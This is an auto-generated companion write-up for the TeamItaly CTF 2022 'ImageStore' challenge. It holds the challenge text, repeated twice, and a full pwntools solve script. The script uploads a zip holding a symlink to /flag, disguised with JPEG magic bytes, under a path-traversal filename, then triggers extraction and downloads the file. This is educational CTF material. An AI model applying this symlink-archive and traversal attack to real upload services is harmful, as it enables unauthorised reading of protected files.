# TeamItaly CTF 2022

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7ED8CDF514AA488B`
> Repository: TeamItaly/TeamItalyCTF-2022
> Original path: ImageStore/README.md
> Source: https://github.com/TeamItaly/TeamItalyCTF-2022/blob/56f6d1c2a951132080269782c451692150518d44/ImageStore/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** TeamItalyCTF 2022
**Difficulty:** 

## Description

I keep too many photos of pizzas on my computer and my drive is almost full. Unfortunately I can't simply upload them to Google Photos because I don't like public cloud. So I decided to write my own CLI service to store all my images! Can you read /flag? This is a remote challenge, you can connect to the service with: nc imagestore.challs.teamitaly.eu 15000 Tip: to input a line longer than 4095 characters on your terminal, run stty -icanon; nc imagestore.challs.teamitaly.eu 15000.

## Concept

I keep too many photos of pizzas on my computer and my drive is almost full. Unfortunately I can't simply upload them to Google Photos because I don't like public cloud. So I decided to write my own CLI service to store all my images! Can you read /flag? This is a remote challenge, you can connect to the service with: nc imagestore.challs.teamitaly.eu 15000 Tip: to input a line longer than 4095 characters on your terminal, run stty -icanon; nc imagestore.challs.teamitaly.eu 15000.

## Objective

Reproduce the documented solution for TeamItaly CTF 2022 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1

## Tools

netcat, python, pwntools, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
import os
import subprocess
from pwn import *

JPEG_MAGIC_BYTES = b'\xff\xd8\xff\xdb'

HOST = os.environ.get("HOST", "imagestore.challs.teamitaly.eu")
PORT = int(os.environ.get("PORT", 15000))

conn = remote(HOST, PORT)

conn.recvuntil(b'> ')
conn.send(b'1\n') # upload an image

initial_path = os.getcwd()
os.chdir('/tmp')

try:
    os.remove('file.zip')
    os.remove('flag')
except:
    pass

subprocess.run(['ln', '-s', '/flag', 'flag'])
subprocess.run(['zip', '--symlinks', 'file.zip', 'flag'])

with open('file.zip', 'rb') as zipfile:
    content = zipfile.read()

os.remove('file.zip')
os.remove('flag')

os.chdir(initial_path)

payload = b64e(JPEG_MAGIC_BYTES + content).encode()

conn.recvuntil(b': ') # image name
conn.send(b'../../tmp/images.zip.zip\n')

conn.recvuntil(b': ') # image payload
conn.send(payload + b'\n')

conn.recvuntil(b'> ')
conn.send(b'4\n') # upload multiple images

conn.recvuntil(b': ') # zip payload
conn.send(b'/\n') # invalid base64

conn.recvuntil(b'> ')
conn.send(b'2\n') # download an image

conn.recvuntil(b'> ')
conn.send(b'0\n') # flag
conn.recvuntil(b'\n')

flag = b64d(conn.recvuntil(b'\n')).decode()

conn.close()

# Print the flag to stdout
print(flag)
```

## Source

- Repository: `TeamItaly/TeamItalyCTF-2022`
- Path: `ImageStore/README.md`
- Commit: `56f6d1c2a951132080269782c451692150518d44`
- URL: https://github.com/TeamItaly/TeamItalyCTF-2022/blob/56f6d1c2a951132080269782c451692150518d44/ImageStore/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
